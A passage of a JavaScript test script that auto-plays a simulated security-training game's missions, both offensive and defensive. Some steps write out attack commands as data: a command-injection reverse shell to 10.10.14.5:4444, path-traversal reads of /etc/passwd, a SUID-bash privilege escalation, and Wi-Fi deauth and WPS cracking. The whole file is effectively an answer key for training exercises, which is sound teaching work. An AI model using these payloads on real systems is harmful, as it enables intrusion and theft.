/* Plays the newer missions step by step from their hints. Wrong answers must be refused, and flags must really appear on screen. */
import initSqlJs from '../node_modules/sql.js/dist/sql-wasm.js';
import fs from 'node:fs';
import { setSQL } from '../src/engine/web.js';
setSQL(
  await initSqlJs({
    wasmBinary: fs.readFileSync(new URL('../node_modules/sql.js/dist/sql-wasm.wasm', import.meta.url)),
  }),
);
const { MISSIONS, TRACKS } = await import('../src/missions/missions.js');
const { newWorld } = await import('../src/engine/kit.js');
const { Shell } = await import('../src/engine/shell.js');
const { Progress } = await import('../src/missions/state.js');
const { strip } = await import('../src/engine/util.js');

const find = (re) => (o) => 'answer ' + (o.match(re)?.[1] ?? 'NOT-FOUND');
const until = (line, re) => ({ line, until: re });
const pw = (line, ...a) => ({ line, answers: a });
const bg = (line) => ({ line, bg: true });
const FLAG = 'FLAG';
/* writes the script that the hint of this step shows into the file that nano opened last */
const write = (edit = (s) => s) => ({ write: edit });
/* the numbers of the fake or the genuine messages */
const sorted = (o, fake) =>
  o.box
    .filter((m) => m.fake === fake)
    .map((m) => m.n)
    .join(' ');
/* what the output of this step must contain by now */
const says = (re) => ({ says: re });
/* per step: commands. A function gets all output so far of this step (and .all = whole mission). */
const PLAY = {
  'term-perms': [
    ['ls -l shared', find(/-rw-rw-rw-.* (\S+)\n/)],
    [(o, m) => `chmod 640 shared/${m._open}`],
    [pw('ssh -i backup_key backup@files01', null)],
    ['chmod 600 backup_key'],
    ['ssh -i backup_key backup@files01'],
    ['chmod 600 vault.txt', 'cat vault.txt', FLAG],
  ],
  'term-services': [
    ['top', find(/COMMAND\n\s*(\d+)/)],
    [(o, m) => `sudo kill ${m._pid}`],
    ['systemctl'],
    ['sudo systemctl start status-page'],
    ['ss -tulpn', find(/127\.0\.0\.1:(\d+)[^\n]*statuspage/)],
    [(o, m) => `curl http://localhost:${m._port}/`, FLAG],
  ],
  'term-crypto': [
    ['base64 -d note.b64'],
    ['cd download', 'sha256sum -c SHA256SUMS', find(/(\S+): FAILED/), 'cd ..'],
    ['cd ~', pw('openssl enc -aes-256-cbc -pbkdf2 -a -in report.txt -out report.enc', 'my own words')],
    [(o) => pw('openssl enc -d -aes-256-cbc -pbkdf2 -a -in vault.enc', o.all.match(/vault\.enc is (\S+)/)[1]), FLAG],
  ],
  'recon-dns': [
    ['dig tayri.lab NS'],
    ['dig @ns1.tayri.lab tayri.lab AXFR'],
    [(o) => find(/staging-old\S+\s+300\s+IN\s+A\s+(\S+)/)(o.all)],
    ['gobuster dir -u http://staging-old.tayri.lab -w /usr/share/wordlists/dirs.txt'],
    ['curl http://staging-old.tayri.lab/backup', 'curl http://staging-old.tayri.lab/backup/deploy-notes.txt', FLAG],
  ],
  'web-lfi': [
    ['curl "http://shop.tayri.lab/download?file=stove.txt"'],
    ['curl "http://shop.tayri.lab/download?file=../../../../etc/passwd"'],
    [(o) => find(/^(\w+):.*:\/home\//m)(o.all)],
    ['curl "http://shop.tayri.lab/download?file=../config.php"'],
    [(o, m) => pw(`ssh ${m._user}@shop.tayri.lab`, o.all.match(/db_pass = "([^"]+)/)[1])],
    ['cat flag.txt', FLAG],
  ],
  'web-cmdi': [
    ['curl -d "host=127.0.0.1" http://shop.tayri.lab/admin/ping'],
    ['curl -d "host=127.0.0.1; id" http://shop.tayri.lab/admin/ping'],
    [bg('nc -lvnp 4444')],
    [
      `curl --data-urlencode "host=127.0.0.1; bash -c 'bash -i >& /dev/tcp/10.10.14.5/4444 0>&1'" http://shop.tayri.lab/admin/ping`,
      'WAIT',
    ],
    [{ line: 'cat /var/www/flag.txt', second: true }, FLAG],
  ],
  'privesc-cron': [
    [pw('ssh deploy@shop.tayri.lab', 'dragon2025'), 'cat /etc/cron.d/*'],
    ['ls -l /opt/backup', find(/-rwxrwxrwx.* (\S+)\n/)],
    [`echo 'cp /bin/bash /tmp/rootbash; chmod 4755 /tmp/rootbash' >> /opt/backup/backup.sh`],
    [until('ls -l /tmp', /rws.*rootbash/)],
    ['/tmp/rootbash -p'],
    ['cat /root/root.txt', FLAG],
  ],
  'def-brute': [
    [
      'ssh ops@web01',
      'sudo grep "Failed password" /var/log/auth.log | grep -o "from [0-9.]*" | sort | uniq -c | sort -rn',
      find(/\d+ from (\S+)/),
    ],
    [`sudo sed -i 's/maxretry = 500/maxretry = 5/' /etc/fail2ban/jail.local`],
    ['sudo systemctl enable --now fail2ban'],
    [(o, m) => until('sudo fail2ban-client status sshd', new RegExp('list:.*' + m._bad))],
    [
      `sudo sed -i 's/^PasswordAuthentication yes/PasswordAuthentication no/' /etc/ssh/sshd_config`,
      'sudo systemctl restart ssh',
    ],
    ['labcheck', FLAG],
  ],
  'def-persist': [
    ['ssh ops@web01', 'sudo ss -tnp', find(/(203\S+):443[^\n]*agent/)],
    [(o) => `sudo kill ${o.all.match(/agent",pid=(\d+)/)[1]}`, until('sudo ss -tnp', /agent/)],
    ['cat /etc/cron.d/*', 'sudo rm /etc/cron.d/man-db-sync', 'sudo pkill -f .agent'],
    [`awk -F: '$3 == 0 {print $1}' /etc/passwd`, 'sudo userdel -r support'],
    ['cat ~/.ssh/authorized_keys', `sed -i '/kali/d' ~/.ssh/authorized_keys`],
    ['labcheck', FLAG],
  ],
  'def-ransom': [
    ['ssh ops@files01 "sudo grep locked /var/log/syslog"', find(/by \w+ on (ws\d+)/)],
    [(o, m) => `sudo isolate ${m._src}`],
    ['ssh ops@files01', 'ls /srv/share'],
    [
      (o, m) =>
        `cd /backup/${m._days[0]} && sha256sum -c SHA256SUMS; cd /backup/${m._days[1]} && sha256sum -c SHA256SUMS; cd /backup/${m._days[2]} && sha256sum -c SHA256SUMS`,
      (o, m) => {
        if ((o.match(/FAILED/g) || []).length !== 4) return 'answer checksums-wrong';
        return 'answer ' + m._days[1];
      },
    ],
    ['sudo rm /srv/share/*.locked', (o, m) => `sudo cp /backup/${m._days[1]}/* /srv/share/`],
    ['labcheck', FLAG],
  ],
  'net-address': [
    ['ip addr', find(/inet (10\.20\.5\.\d+)/)],
    ['ip route', find(/default via (\S+)/)],
    ['ping -c 3 10.20.5.1'],
    ['ip neigh', find(/10\.20\.5\.1 .*lladdr (\S+)/)],
    [(o, m) => `ip route get ${m._far}`, find(/^(\S+) via/m)],
    [(o, m) => `curl http://${m._far}/`, FLAG],
  ],
  'net-ports': [
    ['ss -tulpn', find(/127\.0\.0\.1:(\d+)/)],
    ['nc -zv srv.tayri.lab 80', 'nc -zv srv.tayri.lab 81'],
    ['nmap srv.tayri.lab', find(/(\d+)\/tcp\s+filtered/)],
    ['nmap -p- srv.tayri.lab', find(/(\d{5})\/tcp\s+open/)],
    [(o, m) => `nc srv.tayri.lab ${m._odd}`, FLAG],
  ],
  'net-subnet': [
    ['ipcalc 192.168.40.0/26', find(/Hosts\/Net:\s+(\d+)/)],
    [(o, m) => `ipcalc ${m._host}/26`, find(/Network:\s+([\d.]+)/)],
    [(o) => find(/[\s\S]*Broadcast:\s+(\S+)/)(o.all)],
    [(o, m) => `answer ${{ 25: '/27', 28: '27', 50: '/26', 100: '/25', 12: '/28' }[m._need]}`],
    ['ping -c 2 192.168.40.100', 'ip addr', 'ipcalc 192.168.40.70/29'],
    ['sudo ip addr del 192.168.40.70/29 dev eth0', 'sudo ip addr add 192.168.40.70/26 dev eth0'],
    ['curl http://192.168.40.100/', FLAG],
  ],
  'net-dns': [
    ['dig www.tayri.lab', find(/CNAME\s+(\S+)/)],
    ['dig tayri.lab MX', find(/MX\s+10 (\S+)/)],
    [(o, m) => `dig -x ${m._rev}`, find(/PTR\s+(\S+\.lab)/)],
    ['curl http://intranet.tayri.lab/'],
    ['getent hosts intranet.tayri.lab', 'dig +short intranet.tayri.lab', find(/^(10\.10\.10\.35)$/m)],
    ['cat /etc/hosts', `sudo sed -i '/intranet/d' /etc/hosts`],
    ['curl http://intranet.tayri.lab/', FLAG],
  ],
  'net-route': [
    ['traceroute www', (o) => 'answer ' + ((o.match(/^ ?\d+  /gm) || []).length - 1)],
    ['traceroute vault', find(/(\S+) \([\d.]+\)[^\n]*!N/)],
    ['ssh netadmin@r1', 'ip route'],
    ['sudo ip route add 10.3.0.0/24 via 10.12.0.2'],
    ['exit', 'traceroute vault'],
    ['curl http://10.3.0.10/', FLAG],
  ],
  'net-trouble': [
    ['cat network-card.txt', 'ip link', find(/eth0:.*state (\w+)/)],
    ['sudo ip link set eth0 up', 'ping -c 2 10.50.0.1'],
    ['ping -c 2 198.51.100.10', 'ip route'],
    ['sudo ip route add default via 10.50.0.1', 'ping -c 2 198.51.100.10'],
    [
      'ping -c 1 news.tayri.lab',
      'cat /etc/resolv.conf',
      (o) => `echo "nameserver ${o.all.match(/dns\s+(\S+)/)[1]}" | sudo tee /etc/resolv.conf`,
    ],
    ['curl http://news.tayri.lab/', FLAG],
  ],
  'pkt-handshake': [
    [bg('sudo tcpdump -n -c 3 host 10.10.10.20'), 'nc -zv 10.10.10.20 80', 'WAIT'],
    [bg('sudo tcpdump -n -c 2 port 81'), 'nc -zv 10.10.10.20 81', 'WAIT', find(/20\.81 > [^\n]*Flags (\[\S+\])/)],
    [
      bg('sudo tcpdump -n -c 3 port 8080'),
      'nc -zv 10.10.10.20 8080',
      'WAIT',
      (o) => 'answer ' + (o.match(/IP 10\.10\.10\.20\.8080 >/g) || []).length,
    ],
    [
      bg('sudo tcpdump -n -c 2 port 9000'),
      'nc -zv 10.10.10.20 9000',
      'WAIT',
      (o) => 'answer ' + (/\[R\.\]/.test(o) ? 'closed' : 'filtered'),
    ],
    [bg('sudo tcpdump -n -A -c 5 port 80'), 'curl http://10.10.10.20/', 'WAIT', FLAG],
  ],
  'pkt-cleartext': [
    ['tcpdump -n -r cafe.pcap | head -20'],
    ['tcpdump -n -r cafe.pcap port 80', find(/IP (192\.168\.50\.\d+)\.\d+ >/)],
    ['tcpdump -n -A -r cafe.pcap port 80 | grep pass=', find(/pass=(\S+)/)],
    [
      `tshark -r cafe.pcap -Y 'tls.handshake.extensions_server_name' -T fields -e ip.src -e tls.handshake.extensions_server_name`,
      find(/(bank\S+)/),
    ],
    [
      (o, m) => `curl -i -d "user=nora&pass=${m._pass}" http://shop.tayri.lab/login`,
      (o) => `curl -b "session=${o.match(/session=(\w+)/)[1]}" "http://shop.tayri.lab/invoice?id=1041"`,
      FLAG,
    ],
  ],
  'pkt-scan': [
    [
      `tcpdump -n -r dmz.pcap 'tcp[tcpflags] == tcp-syn' | awk '{print $3}' | cut -d. -f1-4 | sort | uniq -c | sort -rn`,
      find(/\d+ (\d+\.\d+\.\d+\.\d+)/),
    ],
    [
      (o, m) =>
        `tcpdump -n -r dmz.pcap 'src host ${m._bad} and tcp[tcpflags] == tcp-syn' | awk '{print $5}' | sort -u | wc -l`,
      find(/^(\d+)$/m),
    ],
    [
      (o, m) => `tcpdump -n -r dmz.pcap 'dst host ${m._bad} and tcp[tcpflags] == (tcp-syn|tcp-ack)'`,
      (o) =>
        'answer ' +
        [...o.matchAll(/IP 10\.10\.10\.20\.(\d+) >/g)].map((x) => x[1]).find((x) => x !== '22' && x !== '80'),
    ],
    [
      (o, m) =>
        `tshark -r dmz.pcap -Y 'http.request && ip.src == ${m._bad}' -T fields -e http.request.method -e http.request.uri`,
      find(/GET\s+(\S+\.sql)/),
    ],
    [(o, m) => `tcpdump -n -A -r dmz.pcap 'src port ${m._door} and dst host ${m._bad}'`, FLAG],
  ],
  'pkt-beacon': [
    ['tshark -r office.pcap -q -z conv,ip'],
    [
      `tcpdump -n -r office.pcap 'tcp[tcpflags] == tcp-syn and not dst net 198.51.100.0/24'`,
      find(/> (203\.\d+\.\d+\.\d+)\.443/),
    ],
    [
      (o, m) => `tcpdump -ttt -n -r office.pcap 'dst host ${m._c2} and tcp[tcpflags] == tcp-syn'`,
      (o) => {
        const t = [...o.matchAll(/(\d\d):(\d\d):(\d\d)\.\d+ IP/g)][3];
        return `answer ${+t[2] * 60 + +t[3]}`;
      },
    ],
    [(o) => find(/ttt?|IP (10\.60\.0\.\d+)\.\d+ > 203/)(o.all.slice(o.all.lastIndexOf('reading')))],
    [
      (o, m) => `tshark -r office.pcap -Y 'dns.flags.response == 0 && ip.src == ${m._sick}' -T fields -e dns.qry.name`,
      find(/sync\.(\S+)/),
    ],
    [
      `tshark -r office.pcap -Y 'dns.flags.response == 0 && dns.qry.name contains "sync"' -T fields -e dns.qry.name | cut -d. -f1 | tr -d '\\n' | xxd -r -p`,
      FLAG,
    ],
  ],
  'nd-firewall': [
    ['nmap -p 22,5432 db01'],
    ['ssh ops@db01', 'sudo ufw status numbered', find(/\[ ?(\d+)\] 5432 .*Anywhere/)],
    ['sudo ufw deny from 10.10.14.0/24 to any port 5432'],
    ['sudo ufw delete 2', 'sudo ufw allow from 10.10.10.20 to any port 5432'],
    ['sudo ufw allow from 10.10.14.0/24 to any port 22', 'sudo ufw delete allow 22'],
    ['labcheck', FLAG],
  ],
  'nd-segment': [
    ['ssh guest@laptop', 'nc -zv db 5432', 'exit'],
    ['ssh netadmin@router', 'sudo ufw status', find(/(\w+) \(routed\)/)],
    ['sudo ufw route allow from 10.30.10.0/24 to 10.30.20.10 port 80'],
    ['sudo ufw route allow from 10.30.10.5 to any port 22'],
    ['sudo ufw default deny routed'],
    ['exit', 'ssh guest@laptop', 'nc -zv db 5432'],
    ['labcheck', FLAG],
  ],
  'nd-arp': [
    ['traceroute portal.tayri.lab', find(/ 1  \S+ \(([\d.]+)\)/)],
    [
      'ping -c 1 10.40.0.1',
      (o, m) => `ping -c 1 ${m._bad}`,
      'ip neigh',
      (o) => {
        const M = [...o.matchAll(/lladdr (\S+)/g)].map((x) => x[1]);
        return 'answer ' + M.find((x, i) => M.indexOf(x) !== i);
      },
    ],
    ['sudo tcpdump -n -c 2 arp'],
    ['cat inventory.csv', find(/gateway,10\.40\.0\.1,(\S+)/)],
    [(o, m) => `sudo ip neigh replace 10.40.0.1 lladdr ${m._mac} dev eth0 nud permanent`],
    ['traceroute portal.tayri.lab'],
    ['labcheck', FLAG],
  ],
  'for-image': [
    ['cat case/label.txt', 'lsblk', find(/(\w+)\s+2M.*Kestrel/)],
    ['sudo blockdev --setro /dev/sdb'],
    ['sudo dd if=/dev/sdb of=stick.dd bs=1M'],
    ['sha256sum stick.dd'],
    ['mmls stick.dd', find(/0*(\d+)   \d+   \d+   Linux/)],
    ['sudo mount -o ro,loop,offset=1048576 stick.dd /mnt', 'ls -R /mnt'],
    ['labcheck', 'cat /mnt/handover.txt', FLAG],
  ],
  'for-deleted': [
    ['fls -r -d -o 2048 case/laptop.dd', (o) => 'answer ' + (o.match(/\* \d+/g) || []).length],
    [(o) => `icat -o 2048 case/laptop.dd ${o.all.match(/(\d+):\tprices-internal/)[1]} > prices.csv`, 'cat prices.csv'],
    [(o) => `istat -o 2048 case/laptop.dd ${o.all.match(/(\d+):\tprices-internal/)[1]}`, find(/Deleted:\t\S+ (\S+)/)],
    [(o) => `istat -o 2048 case/laptop.dd ${o.all.match(/(\d+):\toffer/)[1]}`, find(/size: (\d+)/)],
    ['foremost -t pdf -i case/laptop.dd -o found', 'ls -R found'],
    ['strings found/pdf/*.pdf', find(/To: (\S+)/)],
    ['strings found/pdf/*.pdf | grep Reference', FLAG],
  ],
  'for-photo': [
    ['file case/shared/*', find(/shared\/(\S+): Zip/)],
    [(o, m) => `unzip case/shared/${m._odd}.jpg`],
    ['exiftool warehouse/gate.jpg', find(/Serial Number\s+: (\d+)/)],
    [
      'exiftool -SerialNumber case/staff/*.jpg',
      (o, m) => 'answer ' + o.match(new RegExp(`staff/(\\w+)\\.jpg\\nSerial Number\\s+: ${m._serial}`))?.[1],
    ],
    ['cat warehouse/read-me.txt', 'unzip -l case/shared/lighthouse.jpg', 'answer lighthouse.jpg'],
    ['unzip case/shared/lighthouse.jpg', 'cat plan.txt', FLAG],
  ],
  'for-memory': [
    ['vol -f case/ws12.mem windows.pstree', find(/WINWORD\.EXE[^\n]*\n\*+ \d+\s+\d+\s+(\S+)/)],
    [
      'vol -f case/ws12.mem windows.cmdline',
      (o) => `echo "${o.match(/-enc (\S+)/)[1]}" | base64 -d | iconv -f utf-16le`,
      find(/http:\/\/([\d.]+)/),
    ],
    ['vol -f case/ws12.mem windows.cmdline | grep svchost', find(/^(\d+)\s+svchost.exe\s+C:\\Users/m)],
    [
      'vol -f case/ws12.mem windows.netscan',
      (o, m) => 'answer ' + o.match(new RegExp(`(\\S+)\\s+ESTABLISHED\\s+${m._pid}\\s`))?.[1],
    ],
    [(o, m) => `vol -f case/ws12.mem windows.memmap --pid ${m._pid} --dump`],
    [(o, m) => `strings pid.${m._pid}.dmp`, FLAG],
  ],
  'for-timeline': [
    ['fls -r -m / -o 2048 case/web01.dd > body.txt', 'mactime -b body.txt > timeline.txt'],
    ['grep " 02:" timeline.txt', find(/\.{0}[.m][.a][.c]b \S+ .*uploads\/(\S+\.php)/)],
    [
      'fls -r -p -o 2048 case/web01.dd | grep access.log',
      (o) => `icat -o 2048 case/web01.dd ${o.match(/(\d+):/)[1]} | grep uploads`,
      find(/^(\S+) .*\?c=/m),
    ],
    ['grep /usr/local/bin timeline.txt', find(/ 02:\S+\s+\d+ \S+b .*bin\/(\S+)/)],
    [
      'fls -r -d -p -o 2048 case/web01.dd',
      (o) => `icat -o 2048 case/web01.dd ${o.match(/(\d+):\troot\/\.bash_history/)[1]}`,
      find(/tar czf \S+ \S+\/(\S+)/),
    ],
    [
      'labcheck',
      (o, m) =>
        `sed -i -e 's/through:/through: ${m._page}/' -e 's/address:/address: ${m._ip}/' -e 's/behind:/behind: ${m._prog}/' -e 's/stole:/stole: ${m._dump}/' case/report.txt`,
      'cat case/report.txt',
    ],
    ['labcheck', FLAG],
  ],
  'mw-triage': [
    ['ls -l samples', 'chmod -x samples/*'],
    ['sha256sum -c vendors.sha256', find(/samples\/(\S+): FAILED/)],
    [(o, m) => `strings samples/${m._bad}`, find(/http:\/\/([\d.]+):/)],
    [(o, m) => `nm -D samples/${m._bad}`, 'cat functions.txt', says(/U XGetImage/), 'answer XGetImage'],
    [
      (o, m) => `sha256sum samples/${m._bad}`,
      (o) => `grep ${o.match(/[0-9a-f]{64}/)[0]} inventory.csv`,
      find(/^(ws\d+),/m),
    ],
    [(o, m) => `strings samples/${m._bad} | grep batch`, FLAG],
  ],
  'mw-cage': [
    ['virsh domiflist cage', (o) => `virsh domif-setlink cage ${o.match(/(\S+)\s+network\s+office/)[1]} down`],
    ['virsh snapshot-create-as cage clean', 'virsh snapshot-list cage'],
    [
      'scp samples/parcel-label user@cage:',
      'ssh user@cage',
      'chmod +x parcel-label',
      'strace -f -o trace.txt ./parcel-label',
      'cat trace.txt',
      find(/openat\(AT_FDCWD, "([^"]+)", O_RDONLY\|O_DIRECTORY/),
    ],
    ['touch Documents/holiday.txt', 'strace -f -o trace.txt ./parcel-label'],
    ['grep O_CREAT trace.txt', find(/autostart\/([^"]+)"/)],
    ['exit', 'cat fakenet.log', find(/asked for (\S+),/)],
    ['virsh snapshot-revert cage clean', 'labcheck', says(/clean snapshot/)],
    ['grep TCP fakenet.log', FLAG],
  ],
  'mw-macro': [
    ['olevba case/offer.docm', find(/AutoExec\s*\|(\w+)/)],
    [
      'olevba case/offer.docm',
      (o) => `echo "${o.match(/a = q\("([^"]+)"/)[1]}" | rev`,
      find(/http:\/\/([\w.]+\.example)\//),
    ],
    [
      'olevba case/offer.docm',
      (o) => `echo ${o.match(/k = "([0-9a-f]+)"/)[1]} | xxd -r -p`,
      (o) => 'answer ' + o.trim().split('\n').at(-1),
    ],
    [(o, m) => `xortool-xor -r ${m._key} -f case/note.dat > note.txt`],
    ['cat note.txt', find(/lock the files on = (.+)/)],
    ['grep batch note.txt', FLAG],
  ],
  'mw-packed': [
    [
      'ls samples',
      (o) =>
        o
          .trim()
          .split(/\s+/)
          .map((n) => `echo ${n}; ent samples/${n}`)
          .join('; '),
      find(/(\w+)\nEntropy = 7\.9/),
    ],
    [
      (o, m) => `upx -d samples/${m._file}`,
      says(/not packed by UPX/),
      (o, m) => `xxd -l 64 samples/${m._file}`,
      (o) => 'answer ' + o.match(/\s(\S{3}!)/)[1],
    ],
    [(o, m) => `sed 's/${m._magic}/UPX!/g' samples/${m._file} > fixed`, 'upx -d fixed'],
    ['strings fixed', find(/if running: (\w+)/)],
    [
      'strings fixed | grep home:',
      (o, m) => `sha256sum samples/${m._file} fixed`,
      (o) =>
        `echo "${[...o.matchAll(/home: (\S+)|([0-9a-f]{64})/g)].map((q) => q[1] || q[2]).join(' ')}" | tee -a iocs.txt`,
    ],
    ['labcheck', FLAG],
  ],
  'mw-yara': [
    ['strings family/* | sort | uniq -c | sort -rn | head -20', find(/4 only one: (\S+)/)],
    [(o, m) => `sed 's/TEXT/${m._mark}/' template.yar > family.yar`, 'yara family.yar family'],
    [
      'yara family.yar clean',
      says(/clean\/news\.txt/),
      "sed -i 's/ \\$a$/ $a and uint32(0) == 0x464c457f/' family.yar",
      'yara family.yar clean',
    ],
    [
      'yara -r family.yar /srv/share',
      (o) =>
        'rm ' +
        o
          .trim()
          .split('\n')
          .map((l) => l.split(' ')[1])
          .join(' '),
    ],
    ['labcheck', FLAG],
  ],
  'mw-outbreak': [
    [
      'scp samples/tallow user@cage:',
      'ssh user@cage',
      'chmod +x tallow',
      'strace -f -o trace.txt ./tallow',
      'cat trace.txt',
      find(/A\? (\S+)"/),
    ],
    ['cat trace.txt', says(/exit_group/), 'answer stop'],
    [
      'exit',
      'ssh ops@ns1',
      (o, m) => `echo "${m._kill}. IN A 10.10.20.9" | sudo tee -a /etc/bind/db.sinkhole`,
      'sudo systemctl reload named',
      'exit',
      until('tail -3 outbreak.log', /has stopped/),
    ],
    [
      'scp ops@files01:/srv/office/handbook.txt.locked .',
      'xortool-xor -f handbook.txt.locked -f handbook.txt',
      find(/([a-z]+\d{3})/),
    ],
    [
      'ssh ops@files01',
      'cd /srv/office',
      (o, m) => `xortool-xor -r ${m._key} -f payroll.csv.locked > payroll.csv`,
      'cat payroll.csv',
    ],
    ['labcheck', FLAG],
  ],
  'wifi-survey': [
    ['cat scope.txt', 'nmcli dev wifi list', (o) => 'answer ' + o.match(/Tayri-Office/g).length],
    ['nmcli dev wifi list', find(/(\S+) +\d+ +\d+ +\S+ *WEP/)],
    ['sudo airmon-ng start wlan0'],
    [
      'sudo airodump-ng wlan0mon',
      (o, m) =>
        find(
          new RegExp(
            `${o.match(/(\S+) .*<length/)?.[1] ?? o.match(/(\S+) .*Tayri-(?:Vault|Boardroom|Payroll|Archive)/)[1]} +\\S+ +-\\d+ +(\\S+)`,
          ),
        )(o),
    ],
    ['sudo airmon-ng stop wlan0mon', 'nmcli dev wifi connect Tayri-Setup'],
    ['ip addr', says(/192\.168\.88\./), 'curl http://192.168.88.1/', FLAG],
  ],
  'wifi-handshake': [
    ['sudo airmon-ng start wlan0', 'sudo airodump-ng wlan0mon', find(/(\d+) +WPA2 .*Tayri-Studio/)],
    [
      (o, m) => bg(`sudo airodump-ng -c ${m._ch} --bssid ${m._bssid} -w studio wlan0mon`),
      'WAIT',
      (o, m) => `sudo aireplay-ng --deauth 5 -a ${m._bssid} wlan0mon`,
      'WAIT',
    ],
    ['aircrack-ng -w /usr/share/wordlists/common.txt studio-01.cap', find(/KEY FOUND! \[ (\S+) \]/)],
    ['sudo airmon-ng stop wlan0mon', (o, m) => `nmcli dev wifi connect Tayri-Studio password ${m._pass}`],
    ['nmap 192.168.50.0/24', (o) => `curl http://${o.match(/(192\.168\.50\.[2-9]\d)/)[1]}:8080/`, FLAG],
  ],
  'wifi-wps': [
    ['sudo airmon-ng start wlan0', 'sudo wash -i wlan0mon', find(/No +(Tayri-\S+)/)],
    ['answer 11000'],
    [(o) => `sudo reaver -i wlan0mon -b ${o.all.match(/(\S+) .*No +Tayri-Annex/)[1]}`, find(/WPA PSK: '(.+?)'/)],
    [
      'sudo airmon-ng stop wlan0mon',
      (o, m) => `nmcli dev wifi connect Tayri-Annex password ${m._pass}`,
      'cat handover.txt',
      (o) => pw('ssh admin@192.168.60.1', o.match(/password {3}(\S+)/)[1]),
    ],
    [
      "sudo sed -i 's/wps_state=2/wps_state=0/' /etc/hostapd/annex.conf",
      "sudo sed -i 's/wpa_passphrase=.*/wpa_passphrase=seven slow green boats/' /etc/hostapd/annex.conf",
      'sudo systemctl restart hostapd',
    ],
    ['labcheck', FLAG],
  ],
  'wifi-twin': [
    [
      'cat access-points.csv',
      'grep Tayri-Office sensors/*.csv',
      (o) =>
        'answer ' + [...o.matchAll(/csv:([^,]+)/g)].map((m) => m[1]).find((b) => !o.split('sensors/')[0].includes(b)),
    ],
    [(o, m) => `grep ${m._twin} sensors/*.csv`, find(/,(open),/)],
    [(o, m) => `grep ${m._twin} sensors/*.csv`, find(/sensors\/(\w+)\.csv:.*-(?:2|3)\d\n/)],
    [(o, m) => `grep ${m._twin} joins.log`, find(/lap-(\w+)/)],
    [
      'ssh ops@fleet01',
      "sudo sed -i 's/security=any/security=wpa/' /etc/fleet/wifi.conf",
      'sudo systemctl restart fleet',
      (o, m) => pw(`sudo passwd ${m._who}`, 'Copper-otter-512', 'Copper-otter-512'),
    ],
    ['labcheck', FLAG],
  ],
  'wifi-harden': [
    ['cat devices.csv', find(/(scan-\d+),.*WPA2\n/)],
    [
      'ssh ops@ap01',
      "sudo sed -i 's/^wpa=3/wpa=2/;s/^wpa_key_mgmt=.*/wpa_key_mgmt=SAE WPA-PSK/;s/^rsn_pairwise=.*/rsn_pairwise=CCMP/;s/^ieee80211w=0/ieee80211w=1/' /etc/hostapd/office.conf",
      'sudo systemctl restart hostapd',
    ],
    [
      "sudo sed -i 's/wpa_passphrase=.*/wpa_passphrase=seven-slow-green-boats/' /etc/hostapd/office.conf",
      "sudo sed -i 's/wps_state=2/wps_state=0/' /etc/hostapd/office.conf",
      'sudo systemctl restart hostapd',
    ],
    [
      "sudo sed -i 's/br-office/br-guest/' /etc/hostapd/guest.conf",
      "sudo sed -i 's/ap_isolate=0/ap_isolate=1/' /etc/hostapd/guest.conf",
      'sudo systemctl restart hostapd',
    ],
    ['labcheck', FLAG],
  ],
  'wifi-jam': [
    [
      'tail -5 /var/log/syslog',
      'cat access-points.csv',
      (o) => 'answer ' + o.match(new RegExp(`(ap0\\d),${o.match(/name of (\S+)/)[1]}`))[1],
    ],
    [
      ...['ap01', 'ap02'].flatMap((h) => [
        `ssh ops@${h}`,
        "sudo sed -i 's/ieee80211w=0/ieee80211w=2/' /etc/hostapd/office.conf",
        'sudo systemctl restart hostapd',
        'exit',
      ]),
    ],
    [
      'cat devices.csv',
      'ssh ops@ap01',
      'sudo hostapd_cli all_sta',
      'exit',
      'ssh ops@ap02',
      'sudo hostapd_cli all_sta',
      'exit',
      (o) => 'answer ' + [...o.matchAll(/(\S+) {2}signal/g)].map((m) => m[1]).find((b) => !o.includes(`,${b}`)),
    ],
    [
      ...['ap01', 'ap02'].flatMap((h) => [
        `ssh ops@${h}`,
        "sudo sed -i 's/wpa_passphrase=.*/wpa_passphrase=seven-slow-green-boats/' /etc/hostapd/office.conf",
        'sudo systemctl restart hostapd',
        'exit',
      ]),
      'ssh ops@fleet01',
      "sudo sed -i 's/^passphrase=.*/passphrase=seven-slow-green-boats/' /etc/fleet/wifi.conf",
      'sudo systemctl restart fleet',
    ],
    ['labcheck', FLAG],
  ],
  'sc-loop': [
    ['for i in 1 2 3; do echo "round $i"; done'],
    [
      'for i in {21..40}; do ping -c 1 10.10.30.$i | grep "bytes from"; done',
      (o) => `answer ${(o.match(/bytes from/g) || []).length}`,
    ],
    ['nano floor.sh', write(), 'bash floor.sh'],
    ['nano floor.sh', write(), 'bash floor.sh', find(/== (\S+)\n<h1>Game/)],
    ['bash floor.sh', FLAG],
  ],
  'sc-pin': [
    ['cat note.txt', (o, m) => `curl "http://door.tayri.lab/open?pin=${m._half}00"`],
    [
      (o, m) =>
        `for pin in {${m._half}00..${m._half}30}; do echo "$pin $(curl -s http://door.tayri.lab/open?pin=$pin)"; done`,
      'answer 429',
    ],
    ['nano open.sh', write((s, m) => s.replace('4200..4299', `${m._half}00..${m._half}99`)), 'bash open.sh'],
    ['echo $((10000 / 10 * 600 / 3600))', find(/(\d+)/)],
    ['bash open.sh', FLAG],
  ],
  'sc-tickets': [
    [
      'curl -s http://files.tayri.lab/export',
      (o) => `curl -s "http://files.tayri.lab/export?ticket=${o.match(/next: (\w+)/)[1]}"`,
    ],
    ["ticket=$(curl -s http://files.tayri.lab/export | grep next | cut -d ' ' -f 2)", 'echo $ticket'],
    ['nano fetch.sh', write(), 'bash fetch.sh', 'wc -c all.b64'],
    ['base64 -d all.b64'],
    ['base64 -d all.b64', FLAG],
  ],
  'sc-fleet': [
    ['for s in $(cat servers.txt); do ssh ops@$s hostname; done', find(/connect to host (\w+)/)],
    [
      'for s in $(cat servers.txt); do echo "$s $(ssh ops@$s grep PermitRootLogin /etc/ssh/sshd_config)"; done',
      (o) => `answer ${o.match(/ yes$/gm).length}`,
    ],
    ['nano harden.sh', write(), 'bash harden.sh'],
    ['cat report.csv'],
    ['labcheck', FLAG],
  ],
  'sc-guard': [
    [
      'ssh ops@web01',
      'sudo grep "Failed password" /var/log/auth.log | grep -o "from [0-9.]*" | sort | uniq -c | sort -rn',
      (o) => `answer ${[...o.matchAll(/^ +(\d+) from/gm)].filter((m) => +m[1] >= 5).length}`,
    ],
    ['cat allow.txt', (o, m) => `answer ${m._ours}`],
    ['nano guard.sh', write(), 'bash guard.sh', 'sudo ufw status'],
    ['labcheck', FLAG],
  ],
  'sc-watch': [
    [
      'ssh ops@web01',
      'for f in /srv/golden/*; do cmp $f /var/www/site/${f##*/}; done',
      find(/\/var\/www\/site\/(\S+) differ/),
    ],
